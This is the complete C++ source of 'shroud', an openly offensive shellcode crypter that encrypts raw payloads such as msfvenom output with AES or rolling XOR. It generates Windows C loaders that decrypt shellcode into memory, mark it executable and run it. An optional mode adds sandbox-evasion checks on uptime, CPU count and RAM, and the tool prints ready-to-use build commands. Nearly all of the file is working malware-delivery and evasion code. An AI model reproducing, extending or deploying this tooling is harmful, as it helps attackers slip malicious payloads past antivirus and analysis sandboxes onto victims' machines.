// SPDX-License-Identifier: MIT
// shroud - shellcode crypter and loader generator
// Encrypts raw shellcode and emits a ready-to-compile C loader.

#include <openssl/evp.h>
#include <openssl/rand.h>

#include <cstdint>
#include <cstdio>
#include <unistd.h>
#include <fstream>
#include <iostream>
#include <sstream>
#include <string>
#include <vector>

namespace {

constexpr const char* kVersion = "0.1.0";

const char* kBanner = R"(
   ___  _                   _
  / __|| |_  _ _  ___  _  _  _| |
  \__ \| ' \| '_|/ _ \| || |/ _` |
  |___/|_||_|_|  \___/ \_,_|\__,_|
          d3xm0s
)";

struct Args {
    std::string input;
    std::string output;
    std::string format = "c";     // c | bin
    std::string mode = "aes";     // aes | xor
    bool evade = false;
    bool no_banner = false;
};

void usage(const char* prog) {
    std::cout <<
        "shroud " << kVersion << " - shellcode crypter and loader generator\n\n"
        "Usage:\n"
        "  " << prog << " -i shellcode.bin [options]\n\n"
        "Options:\n"
        "  -i, --input FILE    raw shellcode (e.g. msfvenom -f raw output)\n"
        "  -o, --output FILE   output file (default: loader.c or enc.bin)\n"
        "  -m, --mode MODE     encryption: aes (AES-256-CBC, default) | xor\n"
        "  -f, --format FMT    output: c (C loader source, default) | bin (blob)\n"
        "  -e, --evade         add sandbox checks to the loader (uptime/RAM/CPU)\n"
        "      --no-banner     suppress the banner\n"
        "  -h, --help          show this help\n"
        "  -v, --version       show version\n\n"
        "Build the generated loader with:\n"
        "  x86_64-w64-mingw32-gcc loader.c -o loader.exe -lbcrypt -s\n";
}

bool parse_args(int argc, char** argv, Args& args) {
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto next = [&](const char* name) -> std::string {
            if (i + 1 >= argc) {
                std::cerr << "error: " << name << " requires a value\n";
                std::exit(2);
            }
            return argv[++i];
        };
        if (a == "-h" || a == "--help") {
            usage(argv[0]);
            std::exit(0);
        } else if (a == "-v" || a == "--version") {
            std::cout << "shroud " << kVersion << "\n";
            std::exit(0);
        } else if (a == "-i" || a == "--input") {
            args.input = next("--input");
        } else if (a == "-o" || a == "--output") {
            args.output = next("--output");
        } else if (a == "-m" || a == "--mode") {
            args.mode = next("--mode");
        } else if (a == "-f" || a == "--format") {
            args.format = next("--format");
        } else if (a == "-e" || a == "--evade") {
            args.evade = true;
        } else if (a == "--no-banner") {
            args.no_banner = true;
        } else {
            std::cerr << "error: unknown option " << a << "\n";
            return false;
        }
    }
    return true;
}

std::vector<uint8_t> read_file(const std::string& path) {
    std::ifstream in(path, std::ios::binary);
    if (!in) {
        return {};
    }
    return {std::istreambuf_iterator<char>(in), std::istreambuf_iterator<char>()};
}

// AES-256-CBC, no padding - we pad the shellcode to a block boundary with
// zero bytes ourselves so the loader needs nothing beyond CNG.
bool aes_encrypt(const std::vector<uint8_t>& plain,
                 std::vector<uint8_t>& enc,
                 std::vector<uint8_t>& key,
                 std::vector<uint8_t>& iv) {
    key.resize(32);
    iv.resize(16);
    if (RAND_bytes(key.data(), 32) != 1 || RAND_bytes(iv.data(), 16) != 1) {
        return false;
    }

    std::vector<uint8_t> padded = plain;
    std::size_t pad = (16 - padded.size() % 16) % 16;
    padded.insert(padded.end(), pad, 0);

    EVP_CIPHER_CTX* ctx = EVP_CIPHER_CTX_new();
    if (ctx == nullptr) {
        return false;
    }
    enc.resize(padded.size() + 16);
    int out1 = 0;
    int out2 = 0;
    bool ok = EVP_EncryptInit_ex(ctx, EVP_aes_256_cbc(), nullptr,
                                 key.data(), iv.data()) == 1 &&
              EVP_CIPHER_CTX_set_padding(ctx, 0) == 1 &&
              EVP_EncryptUpdate(ctx, enc.data(), &out1, padded.data(),
                                static_cast<int>(padded.size())) == 1 &&
              EVP_EncryptFinal_ex(ctx, enc.data() + out1, &out2) == 1;
    EVP_CIPHER_CTX_free(ctx);
    if (!ok) {
        return false;
    }
    enc.resize(static_cast<std::size_t>(out1 + out2));
    return true;
}

// Rolling XOR: 256-byte keystream mixed with the position, so a repeated key
// byte never lands on the same offset modulo.
void xor_encrypt(const std::vector<uint8_t>& plain,
                 std::vector<uint8_t>& enc,
                 std::vector<uint8_t>& key) {
    key.resize(256);
    RAND_bytes(key.data(), static_cast<int>(key.size()));
    enc.resize(plain.size());
    for (std::size_t i = 0; i < plain.size(); ++i) {
        enc[i] = plain[i] ^ key[i & 0xff] ^ static_cast<uint8_t>(i & 0xff);
    }
}

std::string c_array(const std::vector<uint8_t>& data, const std::string& name) {
    std::ostringstream out;
    out << "static const unsigned char " << name << "[] = {\n    ";
    for (std::size_t i = 0; i < data.size(); ++i) {
        char b[8];
        std::snprintf(b, sizeof(b), "0x%02x", data[i]);
        out << b;
        if (i + 1 < data.size()) {
            out << ",";
        }
        out << ((i % 16 == 15) ? "\n    " : " ");
    }
    out << "\n};\n";
    return out.str();
}

const char* kEvadeBlock = R"EVADE(
static int sandbox_check(void) {
    if (GetTickCount64() < 10ULL * 60 * 1000) return 1;  // fresh boot
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return 1;
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < (4ULL << 30)) return 1;        // under 4 GB RAM
    return 0;
}
)EVADE";

std::string emit_c_loader_aes(const std::vector<uint8_t>& enc,
                              const std::vector<uint8_t>& key,
                              const std::vector<uint8_t>& iv,
                              std::size_t plain_len,
                              bool evade) {
    std::ostringstream out;
    out << "// generated by shroud - AES-256-CBC loader (Windows CNG)\n"
           "// build: x86_64-w64-mingw32-gcc loader.c -o loader.exe -lbcrypt -s\n"
           "#include <windows.h>\n"
           "#include <bcrypt.h>\n"
           "#include <stdio.h>\n\n"
        << c_array(enc, "g_enc")
        << c_array(key, "g_key")
        << c_array(iv, "g_iv")
        << "\n#define ENC_LEN " << enc.size() << "\n"
        << "#define SHELLCODE_LEN " << plain_len << "\n\n";
    if (evade) {
        out << kEvadeBlock << "\n";
    }
    out << R"LOADER(
int main(void) {
)LOADER";
    if (evade) {
        out << "    if (sandbox_check()) return 0;\n";
    }
    out << R"LOADER(
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    if (BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0) != 0)
        return 1;
    if (BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
                          (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                          sizeof(BCRYPT_CHAIN_MODE_CBC), 0) != 0)
        return 1;
    if (BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0,
                                   (PUCHAR)g_key, sizeof(g_key), 0) != 0)
        return 1;

    LPVOID mem = VirtualAlloc(NULL, ENC_LEN, MEM_COMMIT | MEM_RESERVE,
                              PAGE_READWRITE);
    if (mem == NULL)
        return 1;

    unsigned char iv_copy[16];
    memcpy(iv_copy, g_iv, sizeof(iv_copy));
    ULONG done = 0;
    if (BCryptDecrypt(hKey, (PUCHAR)g_enc, ENC_LEN, NULL, iv_copy,
                      sizeof(iv_copy), (PUCHAR)mem, ENC_LEN, &done, 0) != 0)
        return 1;

    DWORD old = 0;
    VirtualProtect(mem, SHELLCODE_LEN, PAGE_EXECUTE_READ, &old);
    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    ((void (*)(void))mem)();
    return 0;
}
)LOADER";
    return out.str();
}

std::string emit_c_loader_xor(const std::vector<uint8_t>& enc,
                              const std::vector<uint8_t>& key,
                              std::size_t plain_len,
                              bool evade) {
    std::ostringstream out;
    out << "// generated by shroud - rolling XOR loader\n"
           "// build: x86_64-w64-mingw32-gcc loader.c -o loader.exe -s\n"
           "#include <windows.h>\n"
           "#include <stdio.h>\n\n"
        << c_array(enc, "g_enc")
        << c_array(key, "g_key")
        << "\n#define ENC_LEN " << enc.size() << "\n"
        << "#define SHELLCODE_LEN " << plain_len << "\n\n";
    if (evade) {
        out << kEvadeBlock << "\n";
    }
    out << R"LOADER(
int main(void) {
)LOADER";
    if (evade) {
        out << "    if (sandbox_check()) return 0;\n";
    }
    out << R"LOADER(
    LPVOID mem = VirtualAlloc(NULL, SHELLCODE_LEN, MEM_COMMIT | MEM_RESERVE,
                              PAGE_READWRITE);
    if (mem == NULL)
        return 1;

    unsigned char* p = (unsigned char*)mem;
    for (DWORD i = 0; i < SHELLCODE_LEN; ++i)
        p[i] = g_enc[i] ^ g_key[i & 0xff] ^ (unsigned char)(i & 0xff);

    DWORD old = 0;
    VirtualProtect(mem, SHELLCODE_LEN, PAGE_EXECUTE_READ, &old);
    ((void (*)(void))mem)();
    return 0;
}
)LOADER";
    return out.str();
}

std::string hex_str(const std::vector<uint8_t>& data) {
    std::ostringstream out;
    for (uint8_t b : data) {
        char buf[4];
        std::snprintf(buf, sizeof(buf), "%02x", b);
        out << buf;
    }
    return out.str();
}

}  // namespace

int main(int argc, char** argv) {
    Args args;
    if (!parse_args(argc, argv, args)) {
        return 2;
    }

    if (!args.no_banner) {
        bool color = isatty(STDOUT_FILENO);
        std::cout << (color ? "\033[1m\033[91m" : "") << kBanner
                  << (color ? "\033[0m" : "") << "\n";
    }

    if (args.input.empty()) {
        usage(argv[0]);
        return 2;
    }
    if (args.mode != "aes" && args.mode != "xor") {
        std::cerr << "[!] unknown mode " << args.mode << " (aes|xor)\n";
        return 2;
    }
    if (args.format != "c" && args.format != "bin") {
        std::cerr << "[!] unknown format " << args.format << " (c|bin)\n";
        return 2;
    }

    std::vector<uint8_t> shellcode = read_file(args.input);
    if (shellcode.empty()) {
        std::cerr << "[!] cannot read shellcode from " << args.input << "\n";
        return 1;
    }

    std::vector<uint8_t> enc;
    std::vector<uint8_t> key;
    std::vector<uint8_t> iv;
    if (args.mode == "aes") {
        if (!aes_encrypt(shellcode, enc, key, iv)) {
            std::cerr << "[!] AES encryption failed\n";
            return 1;
        }
    } else {
        xor_encrypt(shellcode, enc, key);
    }

    if (args.output.empty()) {
        args.output = (args.format == "c") ? "loader.c" : "enc.bin";
    }

    if (args.format == "bin") {
        std::ofstream out(args.output, std::ios::binary);
        out.write(reinterpret_cast<const char*>(enc.data()),
                  static_cast<std::streamsize>(enc.size()));
        std::string keyfile = args.output + ".key";
        std::ofstream kf(keyfile);
        kf << "mode=" << args.mode << "\n"
           << "key=" << hex_str(key) << "\n";
        if (args.mode == "aes") {
            kf << "iv=" << hex_str(iv) << "\n";
        }
        kf << "len=" << shellcode.size() << "\n";
        std::cerr << "[+] blob -> " << args.output << " (" << enc.size()
                  << " bytes), key -> " << keyfile << "\n";
        return 0;
    }

    std::string source = (args.mode == "aes")
        ? emit_c_loader_aes(enc, key, iv, shellcode.size(), args.evade)
        : emit_c_loader_xor(enc, key, shellcode.size(), args.evade);

    std::ofstream out(args.output);
    if (!out) {
        std::cerr << "[!] cannot write " << args.output << "\n";
        return 1;
    }
    out << source;

    std::cerr << "[+] " << args.mode << " loader -> " << args.output
              << " (shellcode " << shellcode.size() << " bytes, encrypted "
              << enc.size() << " bytes)\n";
    if (args.mode == "aes") {
        std::cerr << "[*] build: x86_64-w64-mingw32-gcc " << args.output
                  << " -o loader.exe -lbcrypt -s\n";
    } else {
        std::cerr << "[*] build: x86_64-w64-mingw32-gcc " << args.output
                  << " -o loader.exe -s\n";
    }
    return 0;
}
